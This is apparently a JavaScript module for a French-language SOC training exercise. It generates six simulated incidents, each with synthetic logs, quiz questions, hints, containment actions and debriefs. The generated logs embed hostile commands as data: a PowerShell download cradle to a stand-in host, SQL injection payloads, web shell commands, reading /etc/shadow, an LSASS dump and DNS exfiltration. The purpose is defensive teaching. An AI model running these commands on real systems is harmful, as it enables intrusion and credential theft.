// Six attaques. Chacune sait : écrire ses traces, continuer en direct tant qu'on ne l'arrête pas,
// poser ses questions, et dire quelles mesures la contiennent.
import { hote, DOMAINE } from './monde.js';

const b64 = (s) => Buffer.from(s, 'utf16le').toString('base64');
const H = 3600;

export function contexte(r) {
  const melange = (a) => a.map((x) => [r(), x]).sort((x, y) => x[0] - y[0]).map((x) => x[1]);
  const ips = melange(['203.0.113.77', '198.51.100.23', '192.0.2.145', '203.0.113.201', '198.51.100.212', '192.0.2.33', '203.0.113.58']);
  return { ips, melange, r };
}
export function choisir(c, utilisateurs) {
  const p = c.melange(utilisateurs.filter((u) => u.login !== 'admin.sys')); const { r } = c;
  const un = (a) => a[Math.floor(r() * a.length)]; const [a, b, d, e, f, g] = c.ips; const hex = (n) => Array.from({ length: n }, () => Math.floor(r() * 16).toString(16)).join('');
  Object.assign(c, {
    voyageur: p[4], distrait: p[5], destinataires: p.slice(0, 7 + Math.floor(r() * 4)),
    ssh: { ip: a, compte: 'deploy', n: 180 + Math.floor(r() * 120), fichier: `/etc/cron.d/${un(['sysstat-sync', 'logrotate-x', 'apt-daily2'])}` },
    web: { ip: b, param: un(['id', 'ref', 'cat']), page: un(['/produit.php', '/catalogue.php', '/fiche.php']), shell: `${un(['img', 'thumb', 'cache'])}_${hex(4)}.php` },
    phish: { ip: d, domaine: un(['lumen0r-support.example', 'lumenor-rh.example', 'portail-lumenor.example']), victime: p[0], pays: un(['RO', 'BR', 'VN']) },
    c2: { ip: e, domaine: un(['sync-telemetrie.example', 'cdn-etat-client.example', 'api-horloge.example']), victime: p[1], pas: un([45, 60, 90]), doc: `Facture_${2000 + Math.floor(r() * 7000)}.docm`, ordre: un(['ipconfig /all', 'net view /domain', 'tasklist /svc']) },
    ad: { victime: p[2], porte: un(['svc_print', 'adm.support', 'helpdesk02']), services: ['svc_sql', 'svc_web', 'svc_backup', 'svc_print01', 'svc_crm', 'svc_scan'] },
    dns: { ip: f, domaine: un(['stat-relais.example', 'ns-mesure.example', 'edge-compteur.example']), victime: p[3], secret: `PROJET-${un(['AURORE', 'GRANIT', 'MISTRAL'])}-${1000 + Math.floor(r() * 9000)}` },
    reconnaissance: g,
  });
  c.c2.charge = `IEX (New-Object Net.WebClient).DownloadString('http://${c.c2.domaine}/maj/agent.txt')`;
  c.c2.enc = b64(c.c2.charge);
  c.dns.texte = `reference;${c.dns.secret}|devis;184000|marge;22%|client;fournisseur-acier.example|remise;12%|signature;le 14|contact;direction@${DOMAINE}`;
  return c;
}

const sshLigne = (e, t, ok, user, ip, port) => e(t, 'linux:auth', 'WEB01', { app: 'sshd', action: ok ? 'success' : 'failure', user, src_ip: ip, dest_ip: '10.10.2.10', dest_port: 22 }, `sshd[${2000 + (port % 7000)}]: ${ok ? 'Accepted' : 'Failed'} password for ${user} from ${ip} port ${port} ssh2`);
const sysmon = (e, t, u, parent, process, cmdline) => e(t, 'sysmon', u.poste ?? u, { EventCode: 1, user: u.login ?? 'SYSTEM', parent_process: parent, process, cmdline });
const web = (e, t, ip, method, uri, status, ua, bytes) => e(t, 'web', 'WEB01', { src_ip: ip, dest_ip: '10.10.2.10', dest_port: 443, method, uri, status, user_agent: ua, bytes_out: bytes }, `${ip} - - "${method} ${uri} HTTP/1.1" ${status} ${bytes} "-" "${ua}"`);
const vpn = (e, t, u, ip, country, ok, motif) => e(t, 'vpn', 'VPN01', { user: u.login, src_ip: ip, dest_ip: '10.10.2.30', dest_port: 443, country, action: ok ? 'success' : 'failure', ...(motif && { reason: motif }) });
const dnsq = (e, t, u, query, reponse, bloque) => e(t, 'dns', 'DC01', { src_ip: hote(u.poste).ip, dest_ip: '10.10.1.10', dest_port: 53, query, record_type: 'A', answer: bloque ? 'SINKHOLE' : reponse, action: bloque ? 'blocked' : 'allowed' });
const proxy = (e, t, u, domaine, ip, method, url, o) => e(t, 'proxy', 'PROXY', { src_ip: hote(u.poste).ip, dest_ip: ip, dest_port: 80, user: u.login, method, domain: domaine, url: `http://${domaine}${url}`, status: 200, bytes_out: 420, bytes_in: 1200, action: 'allowed', ...o });
const win = (e, t, host, f) => e(t, 'wineventlog', host, f);

function morceaux(c, session) {
  const hex = Buffer.from(c.dns.texte).toString('hex'); const out = [];
  for (let i = 0; i * 32 < hex.length; i++) out.push(`${session}-${String(i).padStart(3, '0')}.${hex.slice(i * 32, i * 32 + 32)}.d.${c.dns.domaine}`);
  return out;
}
const oui = (type, cible) => ({ type, cible });

export const SCENARIOS = [
  {
    id: 'ssh', titre: 'Une nuit agitée sur le serveur web', difficulte: 'Easy', categorie: 'incident-response', tactiques: ['Credential Access', 'Initial Access', 'Persistence'],
    contexte: 'WEB01, le serveur du site public, a reçu un grand nombre d\'échecs de connexion SSH. L\'hébergeur demande si quelqu\'un est entré.',
    generer(c, e, fin) {
      const t0 = fin - 20 * H, s = c.ssh; const noms = ['root', 'admin', 'test', 'ubuntu', 'oracle', 'deploy', 'git', 'postgres'];
      for (let i = 0; i < s.n; i++) sshLigne(e, t0 + i * 4 + c.r() * 3, false, noms[Math.floor(c.r() * noms.length)], s.ip, 40000 + i);
      const t = t0 + s.n * 4 + 20; sshLigne(e, t, true, s.compte, s.ip, 51234);
      const sudo = (dt, m) => e(t + dt, 'linux:auth', 'WEB01', { app: 'sudo', action: 'success', user: s.compte, command: m }, `sudo: ${s.compte} : TTY=pts/0 ; PWD=/home/${s.compte} ; USER=root ; COMMAND=${m}`);
      sudo(40, '/usr/bin/id'); sudo(95, '/usr/bin/cat /etc/shadow'); sudo(180, `/usr/bin/tee ${s.fichier}`); sudo(210, `/usr/bin/chmod 644 ${s.fichier}`);
    },
    pas: 150,
    direct(c, e, t, m) {
      const k = c.ssh, port = 50000 + Math.floor(c.r() * 9000);
      if (m('isolate_host', 'WEB01')) return;
      if (m('block_ip', k.ip)) return e(t, 'firewall', 'FW01', { src_ip: k.ip, dest_ip: '10.10.2.10', dest_port: 22, direction: 'inbound', action: 'blocked', bytes_out: 0 });
      if (m('disable_user', k.compte) || m('reset_user', k.compte)) return e(t, 'linux:auth', 'WEB01', { app: 'sshd', action: 'blocked', user: k.compte, src_ip: k.ip, dest_ip: '10.10.2.10', dest_port: 22 }, `sshd[4242]: Connection closed by authenticating user ${k.compte} ${k.ip} port ${port} [preauth]`);
      sshLigne(e, t, true, k.compte, k.ip, port);
    },
    questions: (c) => [
      { id: 'ip', q: 'Quelle adresse IP mène l\'attaque ?', rep: [c.ssh.ip], ioc: 'IP', indices: ['Les connexions SSH sont dans sourcetype=linux:auth. Compte les échecs par source.', 'sourcetype=linux:auth action=failure | stats count by src_ip | sort -count. Attention : une des sources est interne et connue.'], requete: 'sourcetype=linux:auth app=sshd action=failure | stats count by src_ip | sort -count' },
      { id: 'compte', q: 'Avec quel compte l\'attaquant a-t-il réussi à entrer ?', rep: [c.ssh.compte], ioc: 'Compte', indices: ['Cherche une réussite venant de la même adresse.', 'Ajoute action=success et src_ip=<l\'adresse trouvée>.'], requete: `sourcetype=linux:auth action=success src_ip=${c.ssh.ip} | stats count by user` },
      { id: 'n', q: 'Combien d\'échecs cette adresse a-t-elle produits en tout avant de réussir ?', rep: [String(c.ssh.n)], indices: ['Un simple stats count suffit, avec la bonne adresse et action=failure.', 'Garde la période sur « Tout » : la bande du haut peut couper une partie des événements.'], requete: `sourcetype=linux:auth app=sshd action=failure src_ip=${c.ssh.ip} | stats count` },
      { id: 'persist', q: 'Quel fichier a-t-il créé pour rester sur la machine ? (chemin complet)', rep: [c.ssh.fichier], ioc: 'Fichier', indices: ['Une fois entré, il a utilisé sudo. Le champ command garde la trace.', 'app=sudo user=<compte> | table _time command. La commande tee écrit dans un fichier.'], requete: `app=sudo user=${c.ssh.compte} | table _time command` },
      { id: 'mitre', q: 'Quelle technique MITRE ATT&CK décrit la méthode d\'entrée ? (Txxxx)', rep: ['T1110', 'T1110.001', 'T1110.003', 'T1110.004'], indices: ['La technique s\'appelle Brute Force.', 'Cherche « Brute Force » sur attack.mitre.org : son numéro est entre T1105 et T1115.'] },
    ],
    mesures: (c) => [[oui('block_ip', c.ssh.ip)], [oui('disable_user', c.ssh.compte), oui('reset_user', c.ssh.compte)], [oui('clean_host', 'WEB01')]],
    debrief: (c) => `Force brute SSH depuis ${c.ssh.ip}, puis connexion avec le compte ${c.ssh.compte}. Bloquer l'adresse ne suffit pas : l'attaquant connaît le mot de passe et a posé une tâche cron (${c.ssh.fichier}). Il faut donc aussi changer le secret et supprimer la persistance. En prévention : clés SSH seulement, pas de mot de passe, et SSH fermé à Internet.`,
  },
  {
    id: 'phish', titre: 'Le courriel du support', difficulte: 'Easy', categorie: 'phishing', tactiques: ['Initial Access', 'Credential Access'],
    contexte: 'Une salariée signale un courriel étrange « du support informatique » demandant de reconfirmer son mot de passe. D\'autres l\'ont peut-être reçu.',
    generer(c, e, fin) {
      const t0 = fin - 10 * H, p = c.phish;
      c.destinataires.forEach((u, i) => e(t0 + i * 2, 'mail', 'MAIL01', { sender: `support@${p.domaine}`, sender_domain: p.domaine, recipient: `${u.login}@${DOMAINE}`, subject: 'Action requise : votre mot de passe expire aujourd\'hui', spf: 'fail', src_ip: p.ip, dest_ip: '10.10.2.20', dest_port: 25, action: 'delivered' }));
      const curieux = c.destinataires.slice(1, 3); [p.victime, ...curieux].forEach((u, i) => { dnsq(e, t0 + 600 + i * 400, u, p.domaine, p.ip); proxy(e, t0 + 601 + i * 400, u, p.domaine, p.ip, 'GET', '/connexion', { bytes_in: 18400 }); });
      proxy(e, t0 + 655, p.victime, p.domaine, p.ip, 'POST', '/connexion/valider', { bytes_out: 910, status: 302 });
      vpn(e, t0 + 2700, p.victime, p.ip, p.pays, true); vpn(e, t0 + 5400, p.victime, p.ip, p.pays, true);
      for (let i = 0; i < 25; i++) win(e, t0 + 2800 + i * 11, 'FS01', { EventCode: 5145, user: p.victime.login, src_ip: '10.10.2.30', share: `\\\\FS01\\${['Paie', 'Contrats', 'Banque'][i % 3]}`, action: 'read' });
    },
    pas: 240, direct(c, e, t, m) { const p = c.phish, b = m('block_ip', p.ip), k = m('disable_user', p.victime.login) || m('reset_user', p.victime.login); vpn(e, t, p.victime, p.ip, p.pays, !b && !k, b ? 'adresse bloquée' : k ? 'identifiants refusés' : null); },
    questions: (c) => [
      { id: 'dom', q: 'Quel domaine a envoyé le faux courriel ?', rep: [c.phish.domaine], ioc: 'Domaine', indices: ['Les courriels sont dans sourcetype=mail. Le vrai domaine de l\'entreprise est lumenor.example.', 'Regroupe par sender_domain avec spf=fail. Un des résultats est une infolettre connue.'], requete: 'sourcetype=mail spf=fail | stats count values(subject) by sender_domain' },
      { id: 'n', q: 'Combien de personnes l\'ont reçu ?', rep: [String(c.destinataires.length)], indices: ['Compte les destinataires distincts.', 'sender_domain=<domaine> | stats dc(recipient)'], requete: `sourcetype=mail sender_domain=${c.phish.domaine} | stats dc(recipient)` },
      { id: 'vic', q: 'Qui a saisi son mot de passe ? (identifiant)', rep: [c.phish.victime.login], ioc: 'Compte', indices: ['Ouvrir la page est une requête GET. Envoyer un formulaire en est une autre.', 'sourcetype=proxy domain=<domaine> method=POST'], requete: `sourcetype=proxy domain=${c.phish.domaine} method=POST | table _time user url` },
      { id: 'ip', q: 'Depuis quelle adresse IP ce compte s\'est-il ensuite connecté au VPN de façon anormale ?', rep: [c.phish.ip], ioc: 'IP', indices: ['Regarde sourcetype=vpn pour cette personne.', 'Le champ country montre un pays inattendu.'], requete: `sourcetype=vpn user=${c.phish.victime.login} country!=FR | stats count by src_ip country` },
      { id: 'mitre', q: 'Quelle technique MITRE ATT&CK correspond à l\'envoi de ce courriel ? (Txxxx)', rep: ['T1566', 'T1566.002'], indices: ['La technique s\'appelle Phishing.', 'Son numéro est entre T1560 et T1570. La sous-technique du lien porte le suffixe .002.'] },
    ],
    mesures: (c) => [[oui('purge_mail', c.phish.domaine)], [oui('block_domain', c.phish.domaine)], [oui('disable_user', c.phish.victime.login), oui('reset_user', c.phish.victime.login)]],
    debrief: (c) => `Trois personnes ont ouvert la page, une seule a envoyé son mot de passe : ${c.phish.victime.login}. L'attaquant l'a réutilisé sur le VPN depuis ${c.phish.ip}, puis a parcouru les partages Paie, Contrats et Banque. L'exposition de ces données doit être évaluée avec le DPO (notification à la CNIL sous 72 heures si le risque est avéré). En prévention : double authentification sur le VPN, et rejet des courriels en échec SPF/DMARC.`,
  },
  {
    id: 'c2', titre: 'La facture qui parle toutes les minutes', difficulte: 'Medium', categorie: 'network-forensics', tactiques: ['Execution', 'Persistence', 'Command and Control'],
    contexte: 'L\'antivirus d\'un poste a signalé un PowerShell inhabituel, puis plus rien. Le réseau, lui, continue de parler. Une capture (c2.pcap) a été faite.',
    generer(c, e, fin) {
      const t0 = fin - 6 * H, k = c.c2, u = k.victime;
      sysmon(e, t0, u, 'explorer.exe', 'WINWORD.EXE', `"WINWORD.EXE" /n "C:\\Users\\${u.login}\\Downloads\\${k.doc}"`);
      sysmon(e, t0 + 14, u, 'WINWORD.EXE', 'powershell.exe', `powershell.exe -nop -w hidden -enc ${k.enc}`);
      dnsq(e, t0 + 15, u, k.domaine, k.ip); proxy(e, t0 + 16, u, k.domaine, k.ip, 'GET', '/maj/agent.txt', { bytes_in: 48213, user_agent: 'WindowsPowerShell/5.1' });
      sysmon(e, t0 + 30, u, 'powershell.exe', 'schtasks.exe', 'schtasks.exe /create /sc onlogon /tn "Sync Horloge" /tr "powershell.exe -w hidden -f %APPDATA%\\sync.ps1"');
      for (let t = t0 + 60; t < fin; t += k.pas + (c.r() * 4 - 2)) this.balise(c, e, t);
    },
    balise(c, e, t, o) { proxy(e, t, c.c2.victime, c.c2.domaine, c.c2.ip, 'GET', '/v2/etat', { user_agent: 'Mozilla/5.0 (compatible)', bytes_out: 312, bytes_in: 148, ...o }); },
    pasDe: (c) => c.c2.pas, direct(c, e, t, m) { const k = c.c2; if (m('isolate_host', k.victime.poste) || m('clean_host', k.victime.poste)) return; this.balise(c, e, t, m('block_ip', k.ip) || m('block_domain', k.domaine) ? { action: 'blocked', status: 403, bytes_in: 0 } : {}); },
    questions: (c) => [
      { id: 'hote', q: 'Quel poste est compromis ? (nom de machine)', rep: [c.c2.victime.poste], ioc: 'Machine', indices: ['Cherche les lancements de PowerShell encodé dans sourcetype=sysmon.', 'Deux machines en lancent. Compare parent_process : l\'un des deux parents n\'a aucune raison de lancer PowerShell.'], requete: 'sourcetype=sysmon process=powershell.exe cmdline="*-enc*" | stats count by host parent_process' },
      { id: 'dom', q: 'Le PowerShell est encodé. Quel domaine contacte-t-il ?', rep: [c.c2.domaine], ioc: 'Domaine', indices: ['Le texte après -enc est du base64, et le texte décodé est en UTF-16.', 'Dans Scripts : import base64, puis base64.b64decode(texte).decode("utf-16-le").'], requete: `sourcetype=proxy src_ip=${hote(c.c2.victime.poste).ip} user_agent="WindowsPowerShell*" | table domain url` },
      { id: 'pas', q: 'Combien de secondes séparent deux contacts réguliers, à peu près ?', rep: [], num: [c.c2.pas, 4], indices: ['Trie par _time, puis mesure l\'écart entre deux lignes avec delta.', 'domain=<domaine> | sort _time | delta _time as ecart | stats median(ecart)'], requete: `sourcetype=proxy domain=${c.c2.domaine} url="*/v2/etat" | sort _time | delta _time as ecart | stats median(ecart) as ecart` },
      { id: 'pcap', q: 'Dans la capture c2.pcap, quelle commande le serveur envoie-t-il au poste ?', rep: [c.c2.ordre], indices: ['La capture se télécharge dans cette page. Dans Wireshark, filtre http puis « Suivre le flux ».', 'Une seule réponse contient tache= suivi de la commande. En ligne de commande : tcpdump -nr c2.pcap -A | grep tache'] },
      { id: 'mitre', q: 'Quelle technique MITRE ATT&CK décrit ce canal de contrôle par HTTP ? (Txxxx)', rep: ['T1071', 'T1071.001'], indices: ['La technique s\'appelle Application Layer Protocol.', 'Elle est entre T1070 et T1075. La sous-technique des protocoles web porte le suffixe .001.'] },
    ],
    mesures: (c) => [[oui('isolate_host', c.c2.victime.poste)], [oui('block_domain', c.c2.domaine), oui('block_ip', c.c2.ip)], [oui('clean_host', c.c2.victime.poste)]],
    debrief: (c) => `Document piégé ${c.c2.doc}, macro, PowerShell encodé, puis une balise toutes les ${c.c2.pas} secondes vers ${c.c2.domaine}. Aucune règle fournie ne détecte cette régularité : c'est l'objet d'un exercice de l'onglet Détection. La tâche planifiée « Sync Horloge » aurait relancé l'agent à chaque ouverture de session, d'où le nettoyage en plus de l'isolement. En prévention : bloquer les macros venues d'Internet.`,
  },
  {
    id: 'web', titre: 'Un catalogue trop bavard', difficulte: 'Medium', categorie: 'incident-response', tactiques: ['Reconnaissance', 'Initial Access', 'Persistence'],
    contexte: 'Le catalogue en ligne a ralenti, et un fichier inconnu est apparu dans le dossier des images de WEB01.',
    generer(c, e, fin) {
      const t0 = fin - 15 * H, w = c.web, ua = 'sqlmap/1.8#stable (https://sqlmap.org)';
      [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 993, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443].forEach((p, i) => e(t0 + i * 0.4, 'firewall', 'FW01', { src_ip: w.ip, dest_ip: '10.10.2.10', dest_port: p, direction: 'inbound', action: [22, 80, 443].includes(p) ? 'allowed' : 'blocked', bytes_out: 60 }));
      const inj = ["1'", "1' AND 1=1-- -", "1' AND 1=2-- -", "1' ORDER BY 5-- -", "1' UNION SELECT 1,2,3-- -", "1' UNION SELECT table_name,2,3 FROM information_schema.tables-- -", "1' UNION SELECT login,mdp,3 FROM comptes-- -", "1' AND SLEEP(5)-- -"];
      for (let i = 0; i < 140; i++) { const x = inj[i < 8 ? i : Math.floor(c.r() * 8)]; web(e, t0 + 300 + i * 2.5, w.ip, 'GET', `${w.page}?${w.param}=${encodeURIComponent(x).replace(/%20/g, '+')}`, c.r() < 0.3 ? 500 : 200, ua, 900 + Math.floor(c.r() * 9000)); }
      const nav = 'Mozilla/5.0 (X11; Linux x86_64)'; web(e, t0 + 900, w.ip, 'POST', '/admin/connexion.php', 302, nav, 320); web(e, t0 + 960, w.ip, 'POST', '/admin/envoi-image.php', 200, nav, 512);
      ['whoami', 'uname+-a', 'cat+/var/www/config.php', 'ls+-la+/home'].forEach((x, i) => web(e, t0 + 1000 + i * 35, w.ip, 'GET', `/images/${w.shell}?c=${x}`, 200, nav, 200 + i * 340));
    },
    pas: 180, direct(c, e, t, m) { const w = c.web; if (m('isolate_host', 'WEB01')) return; if (m('block_ip', w.ip)) return e(t, 'firewall', 'FW01', { src_ip: w.ip, dest_ip: '10.10.2.10', dest_port: 443, direction: 'inbound', action: 'blocked', bytes_out: 0 }); web(e, t, w.ip, 'GET', `/images/${w.shell}?c=id`, m('clean_host', 'WEB01') ? 404 : 200, 'Mozilla/5.0 (X11; Linux x86_64)', 210); },
    questions: (c) => [
      { id: 'ip', q: 'Quelle adresse IP attaque le site ?', rep: [c.web.ip], ioc: 'IP', indices: ['Les requêtes du site sont dans sourcetype=web. Regarde les user_agent.', 'Un outil d\'injection SQL connu s\'annonce tout seul : user_agent="sqlmap*".'], requete: 'sourcetype=web user_agent="sqlmap*" | stats count by src_ip' },
      { id: 'param', q: 'Quel paramètre d\'URL est visé par l\'injection ?', rep: [c.web.param], indices: ['Lis le champ uri des requêtes de l\'attaquant.', 'Le paramètre est entre « ? » et « = ».'], requete: 'sourcetype=web user_agent="sqlmap*" | rex field=uri "\\?(?<parametre>\\w+)=" | stats count by parametre' },
      { id: 'shell', q: 'Quel fichier a-t-il déposé pour lancer des commandes ? (nom seul)', rep: [c.web.shell, `/images/${c.web.shell}`], ioc: 'Fichier', indices: ['Un dossier d\'images ne devrait jamais contenir de .php.', 'sourcetype=web uri="/images/*.php*"'], requete: 'sourcetype=web uri="/images/*.php*" | table _time src_ip uri' },
      { id: 'cmd', q: 'Quelle est la première commande lancée par ce fichier ?', rep: ['whoami'], indices: ['Trie ces requêtes du plus ancien au plus récent.', 'La commande est dans le paramètre c.'], requete: 'sourcetype=web uri="/images/*.php*" | sort _time | head 1 | table uri' },
      { id: 'mitre', q: 'Quelle technique MITRE ATT&CK correspond à ce fichier déposé ? (Txxxx.xxx)', rep: ['T1505.003', 'T1505'], indices: ['On appelle ce fichier un web shell.', 'C\'est une sous-technique de Server Software Component, entre T1500 et T1510.'] },
    ],
    mesures: (c) => [[oui('block_ip', c.web.ip)], [oui('clean_host', 'WEB01')]],
    debrief: (c) => `Balayage de ports, injection SQL sur ${c.web.page} (paramètre ${c.web.param}), connexion à l'administration avec un mot de passe volé, puis dépôt de ${c.web.shell}. L'attaquant a lu config.php : les secrets de la base doivent être changés. Isoler WEB01 arrête aussi l'attaque, mais coupe le site public : bloquer l'adresse et nettoyer coûte moins cher. En prévention : requêtes préparées, et interdiction d'exécuter du PHP dans /images.`,
  },
  {
    id: 'ad', titre: 'Un compte de service qui voyage', difficulte: 'Hard', categorie: 'endpoint-windows', tactiques: ['Credential Access', 'Lateral Movement', 'Persistence', 'Defense Evasion'],
    contexte: 'Un nouveau compte est apparu parmi les administrateurs du domaine. Personne à l\'informatique ne l\'a créé.',
    generer(c, e, fin) {
      const t0 = fin - 4 * H, a = c.ad, u = a.victime, ip = hote(u.poste).ip;
      sysmon(e, t0 - 120, u, 'cmd.exe', 'net.exe', 'net group "Domain Admins" /domain'); sysmon(e, t0 - 60, u, 'cmd.exe', 'setspn.exe', 'setspn.exe -T lumenor -Q */*');
      a.services.forEach((s, i) => win(e, t0 + i * 0.7, 'DC01', { EventCode: 4769, user: u.login, service: s, ticket_encryption: '0x17', src_ip: ip, action: 'success' }));
      const t = t0 + 2400; win(e, t, 'FS01', { EventCode: 4624, user: 'svc_backup', logon_type: 3, src_ip: ip, action: 'success' });
      win(e, t + 4, 'FS01', { EventCode: 7045, user: 'svc_backup', service_name: 'PSEXESVC', image_path: '%SystemRoot%\\PSEXESVC.exe' });
      sysmon(e, t + 9, 'FS01', 'PSEXESVC.exe', 'cmd.exe', 'cmd.exe /c whoami /groups'); sysmon(e, t + 60, 'FS01', 'cmd.exe', 'rundll32.exe', 'rundll32.exe comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\d.bin full');
      win(e, t + 600, 'DC01', { EventCode: 4720, user: 'svc_backup', target_user: a.porte, src_ip: ip, action: 'created' }); win(e, t + 612, 'DC01', { EventCode: 4728, user: 'svc_backup', target_user: a.porte, group: 'Domain Admins', src_ip: ip, action: 'added' });
      win(e, t + 700, 'FS01', { EventCode: 1102, user: 'svc_backup', action: 'log_cleared' });
    },
    pas: 210, direct(c, e, t, m) { const a = c.ad, ip = hote(a.victime.poste).ip; if (m('isolate_host', a.victime.poste)) return; const l = ['svc_backup', a.porte].filter((u) => !m('disable_user', u) && !m('reset_user', u)); const u = l.length ? l[Math.floor(c.r() * l.length)] : 'svc_backup'; win(e, t, 'FS01', { EventCode: l.length ? 4624 : 4625, user: u, logon_type: 3, src_ip: ip, action: l.length ? 'success' : 'failure' }); },
    questions: (c) => [
      { id: 'hote', q: 'De quel poste part l\'attaque ? (nom de machine)', rep: [c.ad.victime.poste], ioc: 'Machine', indices: ['Un poste demande soudain des tickets Kerberos pour beaucoup de services (EventCode=4769).', 'Le chiffrement 0x17 (RC4) est l\'indice. src_ip te donne le poste, et l\'onglet Réseau relie l\'adresse au nom.'], requete: 'EventCode=4769 ticket_encryption=0x17 | stats dc(service) by user src_ip' },
      { id: 'svc', q: 'Quel compte de service a été cassé puis réutilisé ?', rep: ['svc_backup'], ioc: 'Compte', indices: ['Après la demande de tickets, un de ces services ouvre une session depuis le même poste.', 'EventCode=4624 src_ip=<adresse du poste> | stats count by user host'], requete: `EventCode=4624 src_ip=${hote(c.ad.victime.poste).ip} user=svc_* | stats count by user host` },
      { id: 'srv', q: 'Sur quel serveur a-t-il exécuté des commandes à distance ?', rep: ['FS01'], ioc: 'Machine', indices: ['L\'outil d\'administration à distance PsExec installe un service. L\'installation d\'un service est l\'événement 7045.', 'EventCode=7045 | table _time host service_name. L\'un des services est un déploiement connu.'], requete: 'EventCode=7045 service_name=PSEXESVC | table host service_name' },
      { id: 'porte', q: 'Quel compte a-t-il créé pour revenir plus tard ?', rep: [c.ad.porte], ioc: 'Compte', indices: ['La création de compte est l\'événement 4720.', 'Le champ target_user donne le compte créé.'], requete: 'EventCode=4720 | table user target_user' },
      { id: 'mitre', q: 'Quelle sous-technique MITRE ATT&CK décrit la demande de tickets du début ? (Txxxx.xxx)', rep: ['T1558.003'], indices: ['La méthode s\'appelle Kerberoasting.', 'C\'est une sous-technique de T1558, Steal or Forge Kerberos Tickets.'] },
    ],
    mesures: (c) => [[oui('disable_user', 'svc_backup'), oui('reset_user', 'svc_backup')], [oui('disable_user', c.ad.porte)], [oui('isolate_host', c.ad.victime.poste)], [oui('clean_host', 'FS01')]],
    debrief: (c) => `Kerberoasting depuis ${c.ad.victime.poste} : tout utilisateur du domaine peut demander un ticket de service, puis en casser le mot de passe hors ligne. svc_backup était trop privilégié et son mot de passe trop faible. Le journal effacé (événement 1102) est lui-même un signal fort. LSASS a été copié sur FS01 : dans un vrai incident, tous les comptes passés par ce serveur sont à renouveler. En prévention : comptes gMSA, chiffrement AES, comptes de service sans droits d'administration.`,
  },
  {
    id: 'dns', titre: 'Des questions sans réponse', difficulte: 'Hard', categorie: 'threat-hunting', tactiques: ['Collection', 'Exfiltration'],
    contexte: 'Un concurrent semble connaître un projet confidentiel. Aucun transfert de fichier suspect n\'apparaît dans les logs web. Cherche ailleurs.',
    generer(c, e, fin) {
      const t0 = fin - 2 * H, d = c.dns; sysmon(e, t0 - 90, d.victime, 'cmd.exe', 'python.exe', `python.exe envoi.py --dns ${d.domaine} "Z:\\Direction\\offre.csv"`);
      c.melange(morceaux(c, 'a1')).forEach((q, i) => { dnsq(e, t0 + i * 7, d.victime, q, d.ip); if (i % 4 === 0) dnsq(e, t0 + i * 7 + 1, d.victime, q, d.ip); });
    },
    pas: 75, direct(c, e, t, m) { const d = c.dns; if (m('isolate_host', d.victime.poste)) return; const l = morceaux(c, 'b7'); c.curseur = ((c.curseur ?? -1) + 1) % l.length; dnsq(e, t, d.victime, l[c.curseur], d.ip, m('block_domain', d.domaine)); },
    questions: (c) => [
      { id: 'dom', q: 'Quel domaine reçoit les données ? (sans les sous-domaines)', rep: [c.dns.domaine], ioc: 'Domaine', indices: ['Un nom de domaine peut transporter des données. Mesure la longueur des requêtes DNS.', 'sourcetype=dns | eval l=len(query) | where l>50. Deux domaines ressortent : l\'un appartient à l\'antivirus.'], requete: 'sourcetype=dns | eval l=len(query) | where l>50 | rex field=query "(?<domaine>[^.]+\\.example)$" | stats count by domaine' },
      { id: 'hote', q: 'Quel poste envoie ces données ? (nom de machine)', rep: [c.dns.victime.poste], ioc: 'Machine', indices: ['Le champ src_ip des requêtes DNS donne l\'adresse.', 'Relie l\'adresse à un nom dans l\'onglet Réseau.'], requete: `sourcetype=dns query="*.${c.dns.domaine}" | stats count by src_ip` },
      { id: 'n', q: 'En combien de morceaux distincts le fichier de la session a1 a-t-il été découpé ?', rep: [String(morceaux(c, 'a1').length)], indices: ['Certains morceaux sont envoyés deux fois.', 'query="a1-*" | stats dc(query)'], requete: 'sourcetype=dns query="a1-*" | stats dc(query)' },
      { id: 'secret', q: 'Reconstitue le fichier. Quelle est la référence du projet ? (PROJET-…)', rep: [c.dns.secret], indices: ['Chaque requête s\'écrit session-numéro.données.d.domaine. Les données sont en hexadécimal, et l\'ordre d\'arrivée est mélangé.', 'Dans Scripts : dédoublonne, trie par numéro, colle les données, puis bytes.fromhex(texte).decode().'] },
      { id: 'mitre', q: 'Quelle technique MITRE ATT&CK décrit cette sortie de données par DNS ? (Txxxx)', rep: ['T1048', 'T1048.003', 'T1041', 'T1071.004'], indices: ['La technique s\'appelle Exfiltration Over Alternative Protocol.', 'Son numéro est entre T1045 et T1050.'] },
    ],
    mesures: (c) => [[oui('isolate_host', c.dns.victime.poste)], [oui('block_domain', c.dns.domaine)]],
    debrief: (c) => `offre.csv est sorti par DNS, un protocole souvent autorisé sans contrôle. Les données étaient en hexadécimal, réparties dans des sous-domaines de ${c.dns.domaine}. Le script lancé à la main sur ${c.dns.victime.poste} oriente vers une action interne : l'enquête passe alors aux RH et au juridique, et l'analyste s'en tient aux faits, sans désigner de coupable. En prévention : un seul résolveur autorisé, et une alerte sur la longueur des requêtes.`,
  },
];
export const scenario = (id) => SCENARIOS.find((s) => s.id === id);
export { sshLigne, sysmon, web, vpn, dnsq, proxy, win };
